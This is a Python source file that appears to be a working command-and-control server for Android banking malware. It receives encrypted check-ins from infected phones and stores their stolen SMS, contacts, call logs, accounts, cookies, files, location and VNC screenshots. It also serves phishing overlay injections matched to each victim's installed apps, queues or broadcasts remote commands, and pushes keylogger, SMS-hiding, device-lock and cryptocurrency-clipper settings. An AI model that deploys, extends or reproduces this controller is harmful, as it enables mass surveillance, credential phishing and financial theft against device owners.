#!/usr/bin/env python3
"""Memory-bounded Engine.IO v3 / Socket.IO + AES-256-CBC Endpoint Controller."""

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs
import base64
import gc
import json
import mimetypes
import os
import queue
import re
import sys
import threading
import time
import uuid

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
STATE_PATH = os.environ.get("ENDPOINT_STATE_PATH", os.path.join(BASE_DIR, "clients_state.json"))
CONFIG_PATH = os.environ.get("ENDPOINT_CONFIG_PATH", os.path.join(BASE_DIR, "endpoint_config.json"))
LOG_PATH = os.environ.get("ENDPOINT_LOG_PATH", os.path.join(BASE_DIR, "test_server.log"))
DATA_ROOT = os.environ.get("ENDPOINT_DATA_ROOT", os.path.join(BASE_DIR, "client_data"))
INJ_ROOT = os.path.join(DATA_ROOT, "_injections")
HOST = os.environ.get("ENDPOINT_HOST", "0.0.0.0")
PORT = int(os.environ.get("ENDPOINT_PORT", "8443"))

MAX_SESSIONS = 500
SESSION_TTL_SEC = 120
MAX_LOG_BYTES = 2 * 1024 * 1024  # 2 MiB log rotation cap

os.makedirs(DATA_ROOT, exist_ok=True)
os.makedirs(INJ_ROOT, exist_ok=True)

_START_TS = int(time.time())
_LOCK = threading.Lock()
_SESSIONS = {}  # sid -> {"queue": Queue, "uid": str|None, "last_seen": float}
_CLIENTS = {}   # uid -> lightweight summary dict (heavy datasets stored on disk per UID)
_STATE_DIRTY = False
_LAST_FLUSH = 0.0

_CONFIG = {
    "aes_key": os.environ.get("ENDPOINT_AES_KEY", "RahAjF0XWXw5dlRqr6ckES5wIKnGkLX0"),
    "aes_iv": os.environ.get("ENDPOINT_AES_IV", "0123456789abcdef"),
    "policy_push": False,
    "lockDevice": "0",
    "offSound": "0",
    "keylogger": "0",
    "hideSMS": "0",
    "clearPush": "0",
    "readPush": "0",
    "clipperEth": "",
    "clipperBtc": "",
    "clipperEnabled": "1",
    "transportMode": "normal",
    "proxyHost": "127.0.0.1",
    "proxyPort": "9050",
    "heartbeatSec": "15",
    "autoSync": "1",
    "arrayUrl": [],
}

_HEAVY_KEYS = ("apps", "contacts", "sms", "call_logs", "accounts", "cookies", "files", "vnc_tree")


def _safe_uid(uid):
    return re.sub(r"[^A-Za-z0-9._\-]", "_", str(uid or "unknown"))


def _client_dir(uid):
    d = os.path.join(DATA_ROOT, _safe_uid(uid))
    os.makedirs(d, exist_ok=True)
    return d


def _datasets_path(uid):
    return os.path.join(_client_dir(uid), "datasets.json")


def _load_datasets(uid):
    p = _datasets_path(uid)
    if os.path.isfile(p):
        try:
            with open(p, "r", encoding="utf-8") as df:
                data = json.load(df)
                if isinstance(data, dict):
                    return data
        except Exception:
            pass
    return {k: ([] if k != "vnc_tree" else {}) for k in _HEAVY_KEYS}


def _save_datasets(uid, data):
    p = _datasets_path(uid)
    tmp = p + ".tmp"
    with open(tmp, "w", encoding="utf-8") as df:
        json.dump(data, df)
    os.replace(tmp, p)


def _load_persisted():
    if os.path.isfile(CONFIG_PATH):
        try:
            with open(CONFIG_PATH, "r", encoding="utf-8") as cf:
                cfg = json.load(cf)
                if len(cfg.get("aes_key", "")) in (16, 24, 32) and len(cfg.get("aes_iv", "")) == 16:
                    _CONFIG.update(cfg)
        except Exception:
            pass
    if os.path.isfile(STATE_PATH):
        try:
            with open(STATE_PATH, "r", encoding="utf-8") as sf:
                data = json.load(sf)
                if isinstance(data, dict):
                    for uid, rec in data.items():
                        # Migrate any inline heavy datasets to per-UID disk files
                        migrated = {}
                        for hk in _HEAVY_KEYS:
                            if hk in rec:
                                migrated[hk] = rec.pop(hk)
                        if migrated:
                            cur = _load_datasets(uid)
                            cur.update(migrated)
                            _save_datasets(uid, cur)
                            rec.setdefault("counts", {})
                            for hk, hv in cur.items():
                                if isinstance(hv, list):
                                    rec["counts"][hk] = len(hv)
                        _CLIENTS[uid] = rec
        except Exception:
            pass


def _flush_state_locked(force=False):
    global _STATE_DIRTY, _LAST_FLUSH
    now = time.monotonic()
    if not force and (not _STATE_DIRTY or (now - _LAST_FLUSH) < 2.0):
        return
    tmp_path = STATE_PATH + ".tmp"
    with open(tmp_path, "w", encoding="utf-8") as sf:
        json.dump(_CLIENTS, sf, indent=2)
    os.replace(tmp_path, STATE_PATH)
    _STATE_DIRTY = False
    _LAST_FLUSH = now


def _save_config_locked():
    tmp_path = CONFIG_PATH + ".tmp"
    with open(tmp_path, "w", encoding="utf-8") as cf:
        json.dump(_CONFIG, cf, indent=2)
    os.replace(tmp_path, CONFIG_PATH)


def log_event(tag, detail):
    line = f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {tag}: {detail}\n"
    with _LOCK:
        try:
            if os.path.isfile(LOG_PATH) and os.path.getsize(LOG_PATH) > MAX_LOG_BYTES:
                rot = LOG_PATH + ".1"
                if os.path.isfile(rot):
                    os.remove(rot)
                os.replace(LOG_PATH, rot)
        except OSError:
            pass
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line)
    sys.stdout.write(line)
    sys.stdout.flush()


def _reap_loop():
    """Periodically prune expired Socket.IO sessions and flush dirty state."""
    while True:
        time.sleep(20)
        now_wall = time.time()
        with _LOCK:
            expired = [
                sid for sid, sess in _SESSIONS.items()
                if (now_wall - sess.get("last_seen", 0)) > SESSION_TTL_SEC
            ]
            for sid in expired:
                _SESSIONS.pop(sid, None)
            if len(_SESSIONS) > MAX_SESSIONS:
                ordered = sorted(_SESSIONS.items(), key=lambda kv: kv[1].get("last_seen", 0))
                for sid, _ in ordered[:len(_SESSIONS) - MAX_SESSIONS]:
                    _SESSIONS.pop(sid, None)
            _flush_state_locked(force=False)
        if expired:
            gc.collect()


def aes_decrypt(b64_text):
    raw = base64.b64decode(b64_text.strip())
    with _LOCK:
        key = _CONFIG["aes_key"].encode("utf-8")
        iv = _CONFIG["aes_iv"].encode("utf-8")
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return unpad(cipher.decrypt(raw), AES.block_size).decode("utf-8", errors="replace")


def aes_encrypt(plain_text):
    with _LOCK:
        key = _CONFIG["aes_key"].encode("utf-8")
        iv = _CONFIG["aes_iv"].encode("utf-8")
    cipher = AES.new(key, AES.MODE_CBC, iv)
    enc = cipher.encrypt(pad(plain_text.encode("utf-8"), AES.block_size))
    return base64.b64encode(enc).decode("ascii")


def eio_frame(packets):
    return "".join(f"{len(pkt)}:{pkt}" for pkt in packets).encode("utf-8")


def parse_eio_payload(data_text):
    packets = []
    idx = 0
    n = len(data_text)
    while idx < n:
        colon = data_text.find(":", idx)
        if colon == -1:
            break
        length_str = data_text[idx:colon]
        if not length_str.isdigit():
            break
        pkt_len = int(length_str)
        start = colon + 1
        end = start + pkt_len
        packets.append(data_text[start:end])
        idx = end
    return packets


def _unwrap_json(val):
    cur = val
    for _ in range(3):
        if isinstance(cur, str):
            stripped = cur.strip()
            if (stripped.startswith('"') and stripped.endswith('"')) or stripped.startswith(("{", "[")):
                try:
                    cur = json.loads(stripped)
                    continue
                except Exception:
                    break
        break
    return cur


def _save_client_artifact(uid, filename, b64_or_bytes):
    safe_name = os.path.basename(filename) or f"artifact_{int(time.time())}.bin"
    safe_name = re.sub(r"[^A-Za-z0-9._\-]", "_", safe_name)
    target = os.path.join(_client_dir(uid), safe_name)
    raw = base64.b64decode(b64_or_bytes.strip()) if isinstance(b64_or_bytes, str) else b64_or_bytes
    with open(target, "wb") as f:
        f.write(raw)
    return safe_name, len(raw)


def _ensure_client_defaults(rec):
    rec.setdefault("logs", [])
    rec.setdefault("media", [])
    rec.setdefault("location", {})
    rec.setdefault("counts", {})
    rec.setdefault("clipper_hits", 0)
    rec.setdefault("pending_commands", [])
    rec.setdefault("command_history", [])
    return rec


def _update_dataset(uid, key, value):
    ds = _load_datasets(uid)
    ds[key] = value
    _save_datasets(uid, ds)
    with _LOCK:
        rec = _ensure_client_defaults(_CLIENTS.setdefault(uid, {"uid": uid}))
        if isinstance(value, list):
            rec["counts"][key] = len(value)
        global _STATE_DIRTY
        _STATE_DIRTY = True


def _touch_client(uid, fields=None, log_entry=None, sid=None, flush_now=False):
    global _STATE_DIRTY
    now = int(time.time())
    with _LOCK:
        rec = _CLIENTS.setdefault(uid, {"uid": uid, "first_seen": now, "last_seen": now})
        _ensure_client_defaults(rec)
        rec["last_seen"] = now
        if sid is not None:
            rec["socket_sid"] = sid
        if fields:
            reserved = {"uid", "logs", "pending_commands", "command_history", "media", "counts", *_HEAVY_KEYS}
            for k, v in fields.items():
                if k not in reserved:
                    rec[k] = v
            if "apps" in fields and isinstance(fields["apps"], list):
                _save_datasets_partial = True
            else:
                _save_datasets_partial = False
        else:
            _save_datasets_partial = False
        if log_entry:
            logs = rec["logs"]
            logs.insert(0, {"ts": now, **log_entry})
            del logs[40:]
        _STATE_DIRTY = True
        _flush_state_locked(force=flush_now)
    if _save_datasets_partial:
        _update_dataset(uid, "apps", fields["apps"])


def _process_structured_log(uid, log_type, raw_logs):
    unwrapped = _unwrap_json(raw_logs)
    now = int(time.time())

    if log_type == "applist" and isinstance(unwrapped, list):
        apps = [item.get("app", item) if isinstance(item, dict) else str(item) for item in unwrapped]
        _update_dataset(uid, "apps", apps)
    elif log_type == "phonenumber":
        obj = unwrapped if isinstance(unwrapped, dict) else {}
        contacts_val = _unwrap_json(obj.get("contacts", unwrapped))
        if isinstance(contacts_val, list):
            _update_dataset(uid, "contacts", contacts_val[:500])
    elif log_type == "smslist":
        obj = unwrapped if isinstance(unwrapped, dict) else {}
        sms_b64 = obj.get("sms", "")
        if isinstance(sms_b64, str) and sms_b64:
            try:
                decoded = base64.b64decode(sms_b64).decode("utf-8", errors="replace")
                parsed_sms = json.loads(decoded)
                if isinstance(parsed_sms, list):
                    _update_dataset(uid, "sms", parsed_sms[:500])
            except Exception:
                pass
    elif log_type == "callLog":
        if isinstance(unwrapped, list):
            _update_dataset(uid, "call_logs", unwrapped[:500])
        elif isinstance(unwrapped, dict):
            _update_dataset(uid, "call_logs", [unwrapped])
    elif log_type == "otheraccounts" and isinstance(unwrapped, list):
        _update_dataset(uid, "accounts", unwrapped[:200])
    elif log_type == "cookies":
        _update_dataset(uid, "cookies", (unwrapped if isinstance(unwrapped, list) else [unwrapped])[:200])
    elif log_type == "clipper":
        with _LOCK:
            rec = _ensure_client_defaults(_CLIENTS.setdefault(uid, {"uid": uid}))
            rec["clipper_hits"] = int(rec.get("clipper_hits", 0)) + 1
            global _STATE_DIRTY
            _STATE_DIRTY = True
    elif log_type in ("photo", "downloadImage", "uploadThumb"):
        items = unwrapped if isinstance(unwrapped, list) else [unwrapped]
        for idx, item in enumerate(items):
            if isinstance(item, dict):
                b64 = item.get("image") or item.get("photo") or item.get("thumb") or item.get("data") or ""
                fname = item.get("name") or f"{log_type}_{now}_{idx}.jpg"
                if b64:
                    try:
                        saved, size = _save_client_artifact(uid, fname, b64)
                        with _LOCK:
                            rec = _ensure_client_defaults(_CLIENTS.setdefault(uid, {"uid": uid}))
                            rec["media"].insert(0, {"name": saved, "size": size, "kind": log_type, "ts": now})
                            del rec["media"][25:]
                            _STATE_DIRTY = True
                    except Exception:
                        pass


def _list_injections():
    items = []
    for fname in sorted(os.listdir(INJ_ROOT)):
        if fname.endswith(".json"):
            try:
                with open(os.path.join(INJ_ROOT, fname), "r", encoding="utf-8") as jf:
                    obj = json.load(jf)
                    items.append({
                        "inject": obj.get("inject", fname[:-5]),
                        "type": obj.get("type", "html"),
                        "auto": obj.get("auto", "0"),
                        "active": bool(obj.get("active", True)),
                        "html_len": len(obj.get("html", "")),
                    })
            except Exception:
                pass
    return items


def _save_injection(pkg, html_b64, icon_b64="", inj_type="html", auto="0", active=True):
    safe_pkg = re.sub(r"[^A-Za-z0-9._\-]", "_", pkg)
    obj = {
        "inject": pkg,
        "html": html_b64,
        "icon": icon_b64,
        "type": inj_type,
        "auto": "1" if str(auto) in ("1", "true", "True") else "0",
        "active": bool(active),
    }
    p = os.path.join(INJ_ROOT, f"{safe_pkg}.json")
    with open(p, "w", encoding="utf-8") as jf:
        json.dump(obj, jf)
    return safe_pkg


def _delete_injection(pkg):
    safe_pkg = re.sub(r"[^A-Za-z0-9._\-]", "_", pkg)
    p = os.path.join(INJ_ROOT, f"{safe_pkg}.json")
    if os.path.isfile(p):
        os.remove(p)
        return True
    return False


def _match_injections_for_apps(apps):
    available = {}
    for fname in os.listdir(INJ_ROOT):
        if fname.endswith(".json"):
            try:
                with open(os.path.join(INJ_ROOT, fname), "r", encoding="utf-8") as jf:
                    obj = json.load(jf)
                    available[obj.get("inject", "")] = obj
            except Exception:
                pass
    if not available:
        return "~no~", "~no~"
    app_set = set(apps or [])
    matched_all = [pkg for pkg in available if not app_set or pkg in app_set]
    matched_active = [pkg for pkg in matched_all if available[pkg].get("active", True)]
    return (";".join(matched_all) if matched_all else "~no~"), (";".join(matched_active) if matched_active else "~no~")


def _snapshot_clients():
    now = int(time.time())
    with _LOCK:
        active_sids = {
            sid for sid, sess in _SESSIONS.items()
            if (now - sess.get("last_seen", 0)) < 60
        }
        items = []
        for uid, rec in _CLIENTS.items():
            copy = dict(rec)
            _ensure_client_defaults(copy)
            copy["online"] = (
                (rec.get("socket_sid") in active_sids)
                or ((now - int(rec.get("last_seen", 0))) < 45)
            )
            items.append(copy)
        items.sort(key=lambda x: x.get("last_seen", 0), reverse=True)
        return {
            "clients": items,
            "config": dict(_CONFIG),
            "injections": _list_injections(),
            "server": {
                "host": HOST,
                "port": PORT,
                "uptime_sec": now - _START_TS,
                "active_sockets": len(active_sids),
                "session_cache_size": len(_SESSIONS),
            },
        }


def _queue_command(uid, command_name, payload_obj):
    cmd_id = uuid.uuid4().hex[:12]
    cmd_item = {
        "id": cmd_id,
        "commands": {
            "command": command_name,
            "payload": payload_obj if isinstance(payload_obj, dict) else {},
        },
    }
    now = int(time.time())
    with _LOCK:
        if uid not in _CLIENTS:
            return None
        rec = _ensure_client_defaults(_CLIENTS[uid])
        rec["pending_commands"].append(cmd_item)
        hist = rec["command_history"]
        hist.insert(0, {
            "id": cmd_id,
            "command": command_name,
            "payload": cmd_item["commands"]["payload"],
            "ts": now,
            "status": "queued",
        })
        del hist[30:]
        sid = rec.get("socket_sid")
        sess = _SESSIONS.get(sid) if sid else None
        _flush_state_locked(force=True)

    if sess:
        envelope = json.dumps({"Commands": [cmd_item]})
        encrypted = aes_encrypt(envelope)
        sess["queue"].put(f'42{json.dumps([uid, encrypted])}')
        with _LOCK:
            pending = _CLIENTS.get(uid, {}).get("pending_commands", [])
            _CLIENTS[uid]["pending_commands"] = [c for c in pending if c.get("id") != cmd_id]
            for h in _CLIENTS[uid].get("command_history", []):
                if h.get("id") == cmd_id:
                    h["status"] = "pushed_socket"
                    break
            _flush_state_locked(force=True)
        log_event("CMD_PUSH", f"uid={uid} cmd={command_name} id={cmd_id} via=socket")
        return {"id": cmd_id, "delivery": "socket"}

    log_event("CMD_QUEUE", f"uid={uid} cmd={command_name} id={cmd_id} via=checkAP")
    return {"id": cmd_id, "delivery": "checkAP"}


class EndpointHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, format, *args):
        return

    def _send_bytes(self, code, content_type, body_bytes, filename=None):
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body_bytes)))
        self.send_header("Access-Control-Allow-Origin", "*")
        if filename:
            self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
        self.end_headers()
        self.wfile.write(body_bytes)

    def _send_json(self, code, obj):
        self._send_bytes(code, "application/json", json.dumps(obj).encode("utf-8"))

    def do_GET(self):
        parsed = urlparse(self.path)
        if parsed.path.startswith("/socket.io"):
            qs = parse_qs(parsed.query)
            sid = qs.get("sid", [None])[0]
            if not sid:
                sid = uuid.uuid4().hex[:20]
                q = queue.Queue()
                q.put("40")
                with _LOCK:
                    _SESSIONS[sid] = {"queue": q, "uid": None, "last_seen": time.time()}
                handshake = json.dumps({
                    "sid": sid,
                    "upgrades": [],
                    "pingInterval": 25000,
                    "pingTimeout": 60000,
                })
                log_event("EIO_HANDSHAKE", f"sid={sid} peer={self.client_address[0]}")
                self._send_bytes(200, "text/plain; charset=UTF-8", eio_frame([f"0{handshake}"]))
                return

            with _LOCK:
                sess = _SESSIONS.get(sid)
                if sess is not None:
                    sess["last_seen"] = time.time()
            if sess is None:
                self._send_bytes(400, "text/plain", b'{"code":1,"message":"Session ID unknown"}')
                return

            try:
                first = sess["queue"].get(timeout=15)
            except queue.Empty:
                first = "2"
            packets = [first]
            while not sess["queue"].empty():
                packets.append(sess["queue"].get_nowait())
            self._send_bytes(200, "text/plain; charset=UTF-8", eio_frame(packets))
            return

        if parsed.path == "/health":
            snap = _snapshot_clients()
            online = sum(1 for c in snap["clients"] if c["online"])
            self._send_json(200, {
                "status": "ok",
                "clients": len(snap["clients"]),
                "online": online,
                "port": PORT,
                "uptime_sec": snap["server"]["uptime_sec"],
                "active_sockets": snap["server"]["active_sockets"],
                "session_cache_size": snap["server"]["session_cache_size"],
            })
            return

        if parsed.path == "/api/clients":
            self._send_json(200, _snapshot_clients())
            return

        if parsed.path.startswith("/api/clients/") and parsed.path.endswith("/data"):
            uid = parsed.path.split("/")[3]
            with _LOCK:
                rec = dict(_CLIENTS[uid]) if uid in _CLIENTS else None
            if rec is None:
                self._send_json(404, {"error": "Client not found"})
                return
            ds = _load_datasets(uid)
            self._send_json(200, {"client": rec, "datasets": ds})
            return

        if parsed.path == "/api/logs":
            lines = []
            if os.path.isfile(LOG_PATH):
                with open(LOG_PATH, "r", encoding="utf-8", errors="replace") as lf:
                    lines = lf.readlines()[-120:]
            self._send_json(200, {"lines": [ln.rstrip("\n") for ln in lines]})
            return

        if parsed.path == "/api/injections":
            self._send_json(200, {"injections": _list_injections()})
            return

        if parsed.path.startswith("/api/clients/") and "/artifact/" in parsed.path:
            parts = parsed.path.split("/")
            if len(parts) >= 6:
                uid = _safe_uid(parts[3])
                fname = os.path.basename(parts[5])
                target = os.path.realpath(os.path.join(DATA_ROOT, uid, fname))
                base = os.path.realpath(os.path.join(DATA_ROOT, uid))
                if target.startswith(base + os.sep) and os.path.isfile(target):
                    ctype = mimetypes.guess_type(target)[0] or "application/octet-stream"
                    with open(target, "rb") as af:
                        self._send_bytes(200, ctype, af.read(), filename=fname)
                    return
            self._send_bytes(404, "text/plain", b"artifact not found")
            return

        self._send_bytes(404, "text/plain", b"not found")

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length) if length > 0 else b""
        parsed = urlparse(self.path)

        if parsed.path.startswith("/socket.io"):
            qs = parse_qs(parsed.query)
            sid = qs.get("sid", [None])[0]
            with _LOCK:
                sess = _SESSIONS.get(sid)
                if sess:
                    sess["last_seen"] = time.time()
            text = body.decode("utf-8", errors="replace")
            for pkt in parse_eio_payload(text):
                if pkt == "2" and sess:
                    sess["queue"].put("3")
                elif pkt.startswith("42"):
                    try:
                        event_arr = json.loads(pkt[2:])
                        ev_name = event_arr[0]
                        ev_arg = event_arr[1] if len(event_arr) > 1 else ""
                        decrypted = aes_decrypt(ev_arg) if isinstance(ev_arg, str) and ev_arg else str(ev_arg)
                        log_event("SOCKET_EVENT", f"sid={sid} event={ev_name} payload={decrypted[:240]}")
                        if ev_name == "login":
                            uid = json.loads(decrypted).get("uid", "")
                            if uid:
                                with _LOCK:
                                    if sess:
                                        sess["uid"] = uid
                                _touch_client(uid, {"peer_ip": self.client_address[0]}, sid=sid, flush_now=True)
                            if sess:
                                sess["queue"].put('42["OnRegister",{}]')
                    except Exception as exc:
                        log_event("SOCKET_PARSE_ERR", f"sid={sid} err={exc}")
            self._send_bytes(200, "text/html", b"ok")
            return

        if parsed.path.startswith("/php/"):
            raw_text = body.decode("utf-8", errors="replace")
            try:
                decrypted = aes_decrypt(raw_text)
                cmd_obj = json.loads(decrypted)
                cmd = cmd_obj.get("command", "")
                uid = cmd_obj.get("uid", "")
                log_event("HTTP_PHP", f"cmd={cmd} uid={uid} bytes={len(decrypted)}")

                if uid:
                    fields = {k: v for k, v in cmd_obj.items() if k not in ("command",)}
                    log_item = None
                    if cmd == "logs":
                        ltype = cmd_obj.get("type", "info")
                        raw_log_payload = cmd_obj.get("logs", "")
                        _process_structured_log(uid, ltype, raw_log_payload)
                        unwrapped = _unwrap_json(raw_log_payload)
                        preview = unwrapped if isinstance(unwrapped, str) else json.dumps(unwrapped)[:300]
                        log_item = {"type": ltype, "application": cmd_obj.get("application", ""), "logs": preview}
                    elif cmd == "location":
                        loc_obj = {"lat": cmd_obj.get("lat"), "lon": cmd_obj.get("lon"), "ts": int(time.time())}
                        with _LOCK:
                            rec = _ensure_client_defaults(_CLIENTS.setdefault(uid, {"uid": uid}))
                            rec["location"] = loc_obj
                        log_item = {"type": "location", "application": "", "logs": json.dumps(loc_obj)}
                    elif cmd == "walk":
                        walk_items = _unwrap_json(cmd_obj.get("info", "[]"))
                        if isinstance(walk_items, list):
                            _update_dataset(uid, "files", walk_items[:500])
                        log_item = {"type": "walk", "application": "", "logs": f"Listed {len(walk_items) if isinstance(walk_items, list) else 0} entries"}
                    elif cmd == "file":
                        fpath = cmd_obj.get("path", "download.bin")
                        b64_file = cmd_obj.get("file", "")
                        if b64_file:
                            saved, size = _save_client_artifact(uid, fpath, b64_file)
                            with _LOCK:
                                rec = _ensure_client_defaults(_CLIENTS.setdefault(uid, {"uid": uid}))
                                rec["media"].insert(0, {"name": saved, "size": size, "kind": "file", "path": fpath, "ts": int(time.time())})
                                del rec["media"][25:]
                            log_item = {"type": "file", "application": "", "logs": f"Saved {saved} ({size} bytes)"}
                    elif cmd == "imgtr":
                        if cmd_obj.get("vnc_image"):
                            saved, size = _save_client_artifact(uid, "vnc_latest.jpg", cmd_obj["vnc_image"])
                            with _LOCK:
                                rec = _ensure_client_defaults(_CLIENTS.setdefault(uid, {"uid": uid}))
                                rec["media"].insert(0, {"name": saved, "size": size, "kind": "vnc_image", "ts": int(time.time())})
                                del rec["media"][25:]
                        if cmd_obj.get("vnc_tree"):
                            _update_dataset(uid, "vnc_tree", _unwrap_json(cmd_obj["vnc_tree"]))
                    elif cmd == "onStartCmd":
                        cmd_id = cmd_obj.get("cmdId", "")
                        with _LOCK:
                            for h in _CLIENTS.get(uid, {}).get("command_history", []):
                                if h.get("id") == cmd_id:
                                    h["status"] = "executed"
                                    break
                        log_item = {"type": "cmd_ack", "application": "", "logs": f"Executed cmd {cmd_id}"}
                    _touch_client(uid, fields=fields, log_entry=log_item, flush_now=(cmd in ("register", "onStartCmd")))

                if cmd == "updateInjections":
                    all_inj, active_inj = _match_injections_for_apps(cmd_obj.get("apps", []))
                    resp_obj = {"allInjections": all_inj, "activeInjection": active_inj}
                elif cmd == "downloadInjections":
                    req_injs = cmd_obj.get("injects", [])
                    chunks = []
                    for pkg in req_injs:
                        safe_pkg = re.sub(r"[^A-Za-z0-9._\-]", "_", str(pkg))
                        p = os.path.join(INJ_ROOT, f"{safe_pkg}.json")
                        if os.path.isfile(p):
                            with open(p, "r", encoding="utf-8") as jf:
                                chunks.append(json.dumps(json.load(jf)))
                    plain = ";;;".join(chunks) if chunks else "~no~"
                    self._send_bytes(200, "text/plain", aes_encrypt(plain).encode("ascii"))
                    return
                elif cmd == "checkAP":
                    commands_json = "0"
                    settings_json = "0"
                    with _LOCK:
                        pending = _CLIENTS.get(uid, {}).pop("pending_commands", []) if uid in _CLIENTS else []
                        if pending:
                            commands_json = json.dumps({"Commands": pending})
                            for item in pending:
                                for h in _CLIENTS[uid].get("command_history", []):
                                    if h.get("id") == item.get("id"):
                                        h["status"] = "delivered_checkAP"
                            _flush_state_locked(force=True)
                        if _CONFIG.get("policy_push"):
                            settings_json = json.dumps({
                                "arrayUrl": json.dumps(_CONFIG.get("arrayUrl", [])),
                                "lockDevice": _CONFIG.get("lockDevice", "0"),
                                "offSound": _CONFIG.get("offSound", "0"),
                                "keylogger": _CONFIG.get("keylogger", "0"),
                                "hideSMS": _CONFIG.get("hideSMS", "0"),
                                "clearPush": _CONFIG.get("clearPush", "0"),
                                "readPush": _CONFIG.get("readPush", "0"),
                                "clipperEth": _CONFIG.get("clipperEth", ""),
                                "clipperBtc": _CONFIG.get("clipperBtc", ""),
                                "clipperEnabled": _CONFIG.get("clipperEnabled", "1"),
                                "transportMode": _CONFIG.get("transportMode", "normal"),
                                "proxyHost": _CONFIG.get("proxyHost", "127.0.0.1"),
                                "proxyPort": _CONFIG.get("proxyPort", "9050"),
                                "heartbeatSec": _CONFIG.get("heartbeatSec", "15"),
                                "autoSync": _CONFIG.get("autoSync", "1"),
                            })
                    _, active_inj = _match_injections_for_apps(_load_datasets(uid).get("apps", []))
                    resp_obj = {"settings": settings_json, "activeInjection": active_inj, "commands": commands_json}
                else:
                    resp_obj = {"status": "ok", "registered": True}

                self._send_bytes(200, "text/plain", aes_encrypt(json.dumps(resp_obj)).encode("ascii"))
            except Exception as exc:
                log_event("HTTP_PHP_ERR", f"path={parsed.path} err={exc}")
                self._send_bytes(400, "text/plain", b"decrypt error")
            return

        if parsed.path.startswith("/api/clients/") and parsed.path.endswith("/command"):
            uid = parsed.path.split("/")[3]
            try:
                req_obj = json.loads(body.decode("utf-8"))
                cmd_name = str(req_obj.get("command", "")).strip()
                payload_obj = req_obj.get("payload") or {}
                if not cmd_name:
                    self._send_json(400, {"error": "Missing command"})
                    return
                res = _queue_command(uid, cmd_name, payload_obj)
                if res is None:
                    self._send_json(404, {"error": "Unknown client UID"})
                    return
                self._send_json(200, {"ok": True, **res})
            except Exception as exc:
                self._send_json(400, {"error": str(exc)})
            return

        if parsed.path.startswith("/api/clients/") and parsed.path.endswith("/delete"):
            uid = parsed.path.split("/")[3]
            with _LOCK:
                existed = uid in _CLIENTS
                if existed:
                    del _CLIENTS[uid]
                    _flush_state_locked(force=True)
            self._send_json(200 if existed else 404, {"ok": existed})
            return

        if parsed.path == "/api/injections":
            try:
                req_obj = json.loads(body.decode("utf-8"))
                pkg = str(req_obj.get("inject", "")).strip()
                html_raw = str(req_obj.get("html", ""))
                is_b64 = bool(req_obj.get("is_base64", False))
                if not pkg or not html_raw:
                    self._send_json(400, {"error": "Missing package or HTML content"})
                    return
                html_b64 = html_raw if is_b64 else base64.b64encode(html_raw.encode("utf-8")).decode("ascii")
                _save_injection(
                    pkg,
                    html_b64,
                    icon_b64=str(req_obj.get("icon", "")),
                    inj_type=str(req_obj.get("type", "html")),
                    auto=req_obj.get("auto", "0"),
                    active=req_obj.get("active", True),
                )
                self._send_json(200, {"ok": True, "injections": _list_injections()})
            except Exception as exc:
                self._send_json(400, {"error": str(exc)})
            return

        if parsed.path.startswith("/api/injections/") and parsed.path.endswith("/delete"):
            pkg = parsed.path.split("/")[3]
            ok = _delete_injection(pkg)
            self._send_json(200 if ok else 404, {"ok": ok, "injections": _list_injections()})
            return

        if parsed.path == "/api/broadcast":
            try:
                req_obj = json.loads(body.decode("utf-8"))
                cmd_name = str(req_obj.get("command", "")).strip()
                payload_obj = req_obj.get("payload") or {}
                online_only = bool(req_obj.get("online_only", True))
                if not cmd_name:
                    self._send_json(400, {"error": "Missing command"})
                    return
                snap = _snapshot_clients()
                dispatched = []
                for c in snap["clients"]:
                    if online_only and not c.get("online"):
                        continue
                    res = _queue_command(c["uid"], cmd_name, payload_obj)
                    if res:
                        dispatched.append({"uid": c["uid"], **res})
                self._send_json(200, {"ok": True, "count": len(dispatched), "dispatched": dispatched})
            except Exception as exc:
                self._send_json(400, {"error": str(exc)})
            return

        if parsed.path == "/api/clients/clear_offline":
            snap = _snapshot_clients()
            offline_uids = [c["uid"] for c in snap["clients"] if not c["online"]]
            with _LOCK:
                for uid in offline_uids:
                    _CLIENTS.pop(uid, None)
                _flush_state_locked(force=True)
            gc.collect()
            self._send_json(200, {"ok": True, "removed": len(offline_uids)})
            return

        if parsed.path == "/api/logs/clear":
            with _LOCK:
                with open(LOG_PATH, "w", encoding="utf-8") as lf:
                    lf.write("")
            self._send_json(200, {"ok": True})
            return

        if parsed.path == "/api/config":
            try:
                req_obj = json.loads(body.decode("utf-8"))
                new_key = str(req_obj.get("aes_key", _CONFIG["aes_key"])).strip()
                new_iv = str(req_obj.get("aes_iv", _CONFIG["aes_iv"])).strip()
                if len(new_key.encode("utf-8")) not in (16, 24, 32) or len(new_iv.encode("utf-8")) != 16:
                    self._send_json(400, {"error": "AES key must be 16/24/32 bytes and IV must be 16 bytes"})
                    return
                with _LOCK:
                    _CONFIG["aes_key"] = new_key
                    _CONFIG["aes_iv"] = new_iv
                    for field in ("policy_push", "lockDevice", "offSound", "keylogger", "hideSMS", "clearPush", "readPush", "clipperEth", "clipperBtc", "clipperEnabled", "transportMode", "proxyHost", "proxyPort", "heartbeatSec", "autoSync"):
                        if field in req_obj:
                            _CONFIG[field] = req_obj[field]
                    if isinstance(req_obj.get("arrayUrl"), list):
                        _CONFIG["arrayUrl"] = req_obj["arrayUrl"]
                    _save_config_locked()
                self._send_json(200, {"ok": True, "config": dict(_CONFIG)})
            except Exception as exc:
                self._send_json(400, {"error": str(exc)})
            return

        self._send_bytes(404, "text/plain", b"not found")


if __name__ == "__main__":
    _load_persisted()
    reaper = threading.Thread(target=_reap_loop, daemon=True)
    reaper.start()
    log_event("SERVER_START", f"Endpoint controller listening on {HOST}:{PORT} (mem-bounded)")
    ThreadingHTTPServer((HOST, PORT), EndpointHandler).serve_forever()
